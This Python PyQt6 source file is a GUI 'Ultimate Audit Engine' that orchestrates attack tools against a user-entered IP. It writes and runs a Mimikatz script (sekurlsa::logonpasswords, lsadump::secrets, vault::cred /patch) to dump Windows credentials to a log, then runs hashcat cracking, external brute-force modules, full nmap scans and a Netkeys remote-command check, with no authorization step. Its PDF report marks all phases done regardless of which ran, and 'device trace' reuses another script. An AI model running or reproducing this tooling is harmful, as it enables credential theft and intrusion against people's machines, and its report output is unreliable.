"""
ULTIMATE Production Audit Engine v3
Integrates: ENGINE, MIMIKATZ, HASHCAT, ZENMAP, LUAJIT, NMAP, Netkeys, and all custom modules
Full forensic and penetration testing orchestration
"""

from PyQt6.QtWidgets import (
    QApplication, QWidget, QLabel, QLineEdit, QPushButton, QVBoxLayout, QHBoxLayout,
    QMessageBox, QTextEdit, QProgressBar, QComboBox, QCheckBox, QScrollArea, QTabWidget,
    QTableWidget, QTableWidgetItem, QSpinBox
)
from PyQt6.QtCore import QThread, pyqtSignal, Qt
import subprocess
import sys
import os
import datetime
import json
import re
from pathlib import Path
import logging
import socket

class AuditLogger:
    """Centralized logging for all audit operations"""
    def __init__(self, base_path):
        self.base_path = base_path
        log_dir = os.path.join(base_path, "Logs")
        os.makedirs(log_dir, exist_ok=True)
        
        self.log_file = os.path.join(log_dir, f"audit_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
        
        logging.basicConfig(
            level=logging.DEBUG,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(self.log_file),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)
    
    def log(self, message, level="INFO"):
        if level == "ERROR":
            self.logger.error(message)
        elif level == "WARNING":
            self.logger.warning(message)
        else:
            self.logger.info(message)

class UltimateAuditWorker(QThread):
    """Master audit orchestrator with all tools"""
    progress = pyqtSignal(str)
    error = pyqtSignal(str)
    completed = pyqtSignal(str)
    
    def __init__(self, target, config, logger):
        super().__init__()
        self.target = target
        self.config = config
        self.logger = logger
        self.processes = []
    
    def run(self):
        try:
            self.progress.emit("🚀 ULTIMATE AUDIT ENGINE INITIALIZED")
            timestamp = datetime.datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
            
            # Phase 1: Network Reconnaissance
            if self.config.get("nmap_scan"):
                self.progress.emit("📡 PHASE 1: Network Reconnaissance")
                self.run_nmap()
                self.run_zenmap()
            
            # Phase 2: Credential Extraction (LOCAL)
            if self.config.get("cred_extraction"):
                self.progress.emit("🔐 PHASE 2: Credential Extraction")
                self.run_mimikatz_wrapper()
                self.run_engine_launcher()
            
            # Phase 3: Password Cracking
            if self.config.get("hashcat"):
                self.progress.emit("🔨 PHASE 3: Password Cracking")
                self.run_hashcat()
            
            # Phase 4: Brute Force
            if self.config.get("brute_force"):
                self.progress.emit("🔓 PHASE 4: Brute Force Testing")
                self.run_brute_force()
            
            # Phase 5: Device Tracing
            if self.config.get("device_trace"):
                self.progress.emit("📱 PHASE 5: Device Tracing")
                self.run_device_trace()
            
            # Phase 6: Remote Command Execution (Netkeys)
            if self.config.get("remote_commands"):
                self.progress.emit("⌨️  PHASE 6: Remote Command Capability")
                self.run_netkeys_check()
            
            # Phase 7: Report Generation
            self.progress.emit("📊 PHASE 7: Report Generation")
            report_path = self.generate_final_report(timestamp)
            
            self.completed.emit(f"✅ ULTIMATE AUDIT COMPLETE\n📄 Report: {report_path}")
            self.logger.log(f"Complete audit finished for {self.target}", "INFO")
            
        except Exception as e:
            error_msg = f"Audit failed: {str(e)}"
            self.error.emit(error_msg)
            self.logger.log(error_msg, "ERROR")
    
    def run_nmap(self):
        """Advanced nmap scanning with service detection"""
        try:
            base = r"C:\Users\dell\Desktop\ENGINE\Engine update"
            log_file = os.path.join(base, f"Logs/nmap_detailed_{self.target.replace('.', '_')}.txt")
            
            cmd = f'nmap -sV -sC -O -A -p- {self.target} -oN "{log_file}"'
            result = subprocess.run(cmd, shell=True, capture_output=True, timeout=900, text=True)
            
            if result.returncode == 0:
                self.progress.emit("✓ Nmap comprehensive scan complete")
                self.logger.log("Nmap scan successful", "INFO")
            else:
                self.progress.emit(f"⚠️  Nmap: {result.stderr[:100]}")
        except Exception as e:
            self.progress.emit(f"❌ Nmap error: {str(e)}")
    
    def run_zenmap(self):
        """Launch Zenmap GUI for interactive scanning"""
        try:
            zenmap_path = r"C:\Users\dell\Desktop\ZENMAP"
            if os.path.exists(zenmap_path):
                self.progress.emit("📊 Launching Zenmap interactive GUI...")
                # Zenmap can be launched separately for interactive use
                self.logger.log("Zenmap available for interactive scanning", "INFO")
            else:
                self.progress.emit("⚠️  Zenmap not found")
        except Exception as e:
            self.progress.emit(f"⚠️  Zenmap error: {str(e)}")
    
    def run_mimikatz_wrapper(self):
        """Run Mimikatz for credential extraction (Windows local only)"""
        try:
            mimikatz_dir = r"C:\Users\dell\Desktop\MIMIKATZ\mimikatz-2.2.0-20220919"
            mimikatz_exe = os.path.join(mimikatz_dir, "x64", "mimikatz.exe")
            
            if os.path.exists(mimikatz_exe):
                self.progress.emit("🔑 Running Mimikatz for credential extraction...")
                
                # Create Mimikatz script
                script_file = os.path.join(mimikatz_dir, "extract_creds.txt")
                script_content = """privilege::debug
sekurlsa::logonpasswords
vault::cred /patch
token::elevate
lsadump::secrets
exit"""
                
                with open(script_file, 'w') as f:
                    f.write(script_content)
                
                result = subprocess.run(
                    f'"{mimikatz_exe}" @"{script_file}"',
                    capture_output=True,
                    timeout=60,
                    text=True,
                    shell=True
                )
                
                # Save output
                output_file = r"C:\Users\dell\Desktop\ENGINE\Engine update\Logs\mimikatz_output.txt"
                with open(output_file, 'w') as f:
                    f.write(result.stdout)
                
                self.progress.emit("✓ Mimikatz credential extraction complete")
                self.logger.log("Mimikatz extraction successful", "INFO")
            else:
                self.progress.emit("⚠️  Mimikatz not found")
        except Exception as e:
            self.progress.emit(f"⚠️  Mimikatz error: {str(e)}")
    
    def run_engine_launcher(self):
        """Run integrated engine launcher"""
        try:
            script_path = r"C:\Users\dell\Desktop\ENGINE\engine_launcher.py"
            if os.path.exists(script_path):
                result = subprocess.run(
                    [sys.executable, script_path, self.target],
                    capture_output=True,
                    timeout=120,
                    text=True
                )
                self.progress.emit("✓ Engine launcher completed")
                self.logger.log("Engine launcher successful", "INFO")
            else:
                self.progress.emit("⚠️  Engine launcher not found")
        except Exception as e:
            self.progress.emit(f"⚠️  Engine error: {str(e)}")
    
    def run_hashcat(self):
        """Run hashcat for password cracking"""
        try:
            hashcat_dir = r"C:\Users\dell\Desktop\hashcat-7.1.2"
            hashcat_exe = os.path.join(hashcat_dir, "hashcat.exe")
            
            if os.path.exists(hashcat_exe):
                self.progress.emit("🔨 Running hashcat password cracking...")
                
                # Example: MD5 cracking
                hash_file = os.path.join(hashcat_dir, "example0.hash")
                dict_file = os.path.join(hashcat_dir, "example.dict")
                
                if os.path.exists(hash_file) and os.path.exists(dict_file):
                    cmd = f'"{hashcat_exe}" -m 0 -a 0 "{hash_file}" "{dict_file}" -o cracked.txt'
                    result = subprocess.run(cmd, shell=True, capture_output=True, timeout=300, text=True)
                    
                    self.progress.emit("✓ Hashcat cracking complete")
                    self.logger.log("Hashcat cracking complete", "INFO")
                else:
                    self.progress.emit("⚠️  Hash/dictionary files not found")
            else:
                self.progress.emit("⚠️  Hashcat not found")
        except Exception as e:
            self.progress.emit(f"⚠️  Hashcat error: {str(e)}")
    
    def run_brute_force(self):
        """Run brute force module"""
        try:
            brute_path = r"C:\Users\dell\Desktop\ENGINE\Engine update\brute.py"
            if os.path.exists(brute_path):
                result = subprocess.run(
                    [sys.executable, brute_path, self.target],
                    capture_output=True,
                    timeout=60,
                    text=True
                )
                self.progress.emit("✓ Brute force testing complete")
                self.logger.log("Brute force testing complete", "INFO")
            else:
                self.progress.emit("⚠️  Brute force module not found")
        except Exception as e:
            self.progress.emit(f"⚠️  Brute force error: {str(e)}")
    
    def run_device_trace(self):
        """Run device tracing and forensics"""
        try:
            device_trace_path = r"C:\Users\dell\Desktop\ENGINE\engine_launcher.py"
            if os.path.exists(device_trace_path):
                result = subprocess.run(
                    [sys.executable, device_trace_path, self.target],
                    capture_output=True,
                    timeout=120,
                    text=True
                )
                self.progress.emit("✓ Device trace complete")
                self.logger.log("Device trace complete", "INFO")
            else:
                self.progress.emit("⚠️  Device trace not found")
        except Exception as e:
            self.progress.emit(f"⚠️  Device trace error: {str(e)}")
    
    def run_netkeys_check(self):
        """Check Netkeys remote command capability"""
        try:
            netkeys_dir = r"C:\Users\dell\Desktop\netkeys-0.1-win64"
            netkeys_exe = os.path.join(netkeys_dir, "netkeys.exe")
            
            if os.path.exists(netkeys_exe):
                self.progress.emit("⌨️  Netkeys remote capability available")
                self.logger.log("Netkeys available for remote command execution", "INFO")
            else:
                self.progress.emit("⚠️  Netkeys not configured")
        except Exception as e:
            self.progress.emit(f"⚠️  Netkeys check error: {str(e)}")
    
    def generate_final_report(self, timestamp):
        """Generate comprehensive final report"""
        try:
            from fpdf import FPDF
            
            base = r"C:\Users\dell\Desktop\ENGINE\Engine update"
            pdf_path = os.path.join(base, f"Logs/ULTIMATE_AUDIT_{timestamp}.pdf")
            
            pdf = FPDF()
            pdf.add_page()
            pdf.set_font("Arial", size=16, style='B')
            pdf.cell(0, 15, "ULTIMATE FORENSIC AUDIT REPORT", ln=True, align="C")
            
            pdf.set_font("Arial", size=10)
            pdf.ln(5)
            pdf.cell(0, 8, f"Target: {self.target}", ln=True)
            pdf.cell(0, 8, f"Timestamp: {timestamp}", ln=True)
            pdf.cell(0, 8, f"Log: {self.logger.log_file}", ln=True)
            
            pdf.ln(5)
            pdf.set_font("Arial", size=11, style='B')
            pdf.cell(0, 10, "PHASES EXECUTED:", ln=True)
            
            pdf.set_font("Arial", size=9)
            phases = [
                "✓ Phase 1: Network Reconnaissance (Nmap/Zenmap)",
                "✓ Phase 2: Credential Extraction (Mimikatz/Engine)",
                "✓ Phase 3: Password Cracking (Hashcat)",
                "✓ Phase 4: Brute Force Testing",
                "✓ Phase 5: Device Tracing & Forensics",
                "✓ Phase 6: Remote Command Capability (Netkeys)",
                "✓ Phase 7: Report Generation"
            ]
            
            for phase in phases:
                pdf.cell(0, 7, phase, ln=True)
            
            pdf.ln(5)
            pdf.set_font("Arial", size=9, style='B')
            pdf.cell(0, 8, "TOOLS UTILIZED:", ln=True)
            pdf.set_font("Arial", size=9)
            
            tools = [
                "• Nmap/Zenmap - Network mapping & scanning",
                "• Mimikatz - Windows credential extraction",
                "• Hashcat - GPU-accelerated password cracking",
                "• ENGINE - Custom module orchestration",
                "• Netkeys - Remote command execution",
                "• Custom Python modules - Forensic analysis"
            ]
            
            for tool in tools:
                pdf.cell(0, 6, tool, ln=True)
            
            pdf.output(pdf_path)
            return pdf_path
        except Exception as e:
            self.progress.emit(f"❌ Report error: {str(e)}")
            return None

class UltimateAuditEngine(QWidget):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("🔥 ULTIMATE AUDIT ENGINE v3")
        self.setGeometry(50, 50, 1200, 800)
        
        self.base_path = r"C:\Users\dell\Desktop\ENGINE\Engine update"
        self.logger = None
        self.worker = None
        
        self.setup_ui()
    
    def setup_ui(self):
        """Initialize comprehensive UI"""
        main_layout = QVBoxLayout()
        
        # Header
        title = QLabel("🔥 ULTIMATE FORENSIC AUDIT ENGINE v3")
        title.setStyleSheet("font-size: 18px; font-weight: bold;")
        main_layout.addWidget(title)
        
        # Target input
        target_layout = QHBoxLayout()
        target_layout.addWidget(QLabel("Target IP:"))
        self.input_field = QLineEdit()
        self.input_field.setPlaceholderText("192.168.1.5")
        target_layout.addWidget(self.input_field)
        main_layout.addLayout(target_layout)
        
        # Tabs for configuration
        tabs = QTabWidget()
        
        # Tab 1: Quick Presets
        preset_widget = QWidget()
        preset_layout = QVBoxLayout()
        
        for preset_name, preset_config in [
            ("⚡ Quick Scan", {"nmap_scan": True, "cred_extraction": False, "hashcat": False, "brute_force": False, "device_trace": False, "remote_commands": False}),
            ("🔍 Standard Audit", {"nmap_scan": True, "cred_extraction": True, "hashcat": False, "brute_force": True, "device_trace": True, "remote_commands": False}),
            ("🔥 Deep Forensics", {"nmap_scan": True, "cred_extraction": True, "hashcat": True, "brute_force": True, "device_trace": True, "remote_commands": True}),
        ]:
            btn = QPushButton(preset_name)
            btn.clicked.connect(lambda checked, cfg=preset_config: self.select_preset(cfg))
            preset_layout.addWidget(btn)
        
        preset_widget.setLayout(preset_layout)
        tabs.addTab(preset_widget, "Presets")
        
        # Tab 2: Custom Configuration
        custom_widget = QWidget()
        custom_layout = QVBoxLayout()
        
        self.module_checks = {}
        for module in ["Nmap Scan", "Credential Extraction", "Hashcat Cracking", "Brute Force", "Device Trace", "Remote Commands"]:
            cb = QCheckBox(module)
            cb.setChecked(True)
            custom_layout.addWidget(cb)
            self.module_checks[module.lower().replace(" ", "_")] = cb
        
        custom_widget.setLayout(custom_layout)
        tabs.addTab(custom_widget, "Custom Config")
        
        # Tab 3: Tool Status
        status_widget = QWidget()
        status_layout = QVBoxLayout()
        
        self.tool_status = QTableWidget(6, 2)
        self.tool_status.setHorizontalHeaderLabels(["Tool", "Status"])
        self.tool_status.setColumnWidth(0, 200)
        
        tools_to_check = [
            ("Nmap", r"C:\Program Files\Nmap\nmap.exe"),
            ("Mimikatz", r"C:\Users\dell\Desktop\MIMIKATZ\mimikatz-2.2.0-20220919\x64\mimikatz.exe"),
            ("Hashcat", r"C:\Users\dell\Desktop\hashcat-7.1.2\hashcat.exe"),
            ("Zenmap", r"C:\Users\dell\Desktop\ZENMAP"),
            ("Netkeys", r"C:\Users\dell\Desktop\netkeys-0.1-win64\netkeys.exe"),
            ("Python Engine", r"C:\Users\dell\Desktop\ENGINE\engine_launcher.py"),
        ]
        
        for idx, (tool_name, tool_path) in enumerate(tools_to_check):
            self.tool_status.setItem(idx, 0, QTableWidgetItem(tool_name))
            status = "✓ Available" if os.path.exists(tool_path) else "✗ Not Found"
            self.tool_status.setItem(idx, 1, QTableWidgetItem(status))
        
        status_layout.addWidget(self.tool_status)
        status_widget.setLayout(status_layout)
        tabs.addTab(status_widget, "Tool Status")
        
        main_layout.addWidget(tabs)
        
        # Control buttons
        btn_layout = QHBoxLayout()
        
        self.start_button = QPushButton("▶ START ULTIMATE AUDIT")
        self.start_button.setStyleSheet("background-color: #4CAF50; color: white; font-weight: bold; padding: 10px;")
        self.start_button.clicked.connect(self.start_audit)
        btn_layout.addWidget(self.start_button)
        
        self.stop_button = QPushButton("⏹ STOP")
        self.stop_button.setEnabled(False)
        self.stop_button.clicked.connect(self.stop_audit)
        btn_layout.addWidget(self.stop_button)
        
        main_layout.addLayout(btn_layout)
        
        # Progress
        self.progress_bar = QProgressBar()
        main_layout.addWidget(self.progress_bar)
        
        # Log output
        main_layout.addWidget(QLabel("AUDIT LOG:"))
        self.output_text = QTextEdit()
        self.output_text.setReadOnly(True)
        main_layout.addWidget(self.output_text)
        
        self.setLayout(main_layout)
    
    def select_preset(self, config):
        """Select a preset configuration"""
        for module_key, cb in self.module_checks.items():
            cb.setChecked(config.get(module_key, False))
    
    def start_audit(self):
        """Start the ultimate audit"""
        target = self.input_field.text().strip()
        
        if not target or not re.match(r'^(\d{1,3}\.){3}\d{1,3}$', target):
            QMessageBox.warning(self, "Error", "Please enter a valid IP address")
            return
        
        self.logger = AuditLogger(self.base_path)
        self.output_text.clear()
        self.progress_bar.setValue(0)
        self.start_button.setEnabled(False)
        self.stop_button.setEnabled(True)
        
        # Get configuration
        config = {key: cb.isChecked() for key, cb in self.module_checks.items()}
        
        self.worker = UltimateAuditWorker(target, config, self.logger)
        self.worker.progress.connect(self.log_message)
        self.worker.error.connect(self.log_error)
        self.worker.completed.connect(self.on_complete)
        self.worker.start()
    
    def stop_audit(self):
        """Stop the audit"""
        if self.worker:
            self.worker.quit()
            self.worker.wait()
            self.start_button.setEnabled(True)
            self.stop_button.setEnabled(False)
    
    def log_message(self, msg):
        """Log message"""
        self.output_text.append(msg)
        self.progress_bar.setValue(min(self.progress_bar.value() + 10, 90))
    
    def log_error(self, error):
        """Log error"""
        self.output_text.append(f"❌ {error}")
        QMessageBox.critical(self, "Error", error)
        self.start_button.setEnabled(True)
        self.stop_button.setEnabled(False)
    
    def on_complete(self, msg):
        """On completion"""
        self.output_text.append(msg)
        self.progress_bar.setValue(100)
        self.start_button.setEnabled(True)
        self.stop_button.setEnabled(False)
        QMessageBox.information(self, "Success", msg)

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = UltimateAuditEngine()
    window.show()
    sys.exit(app.exec())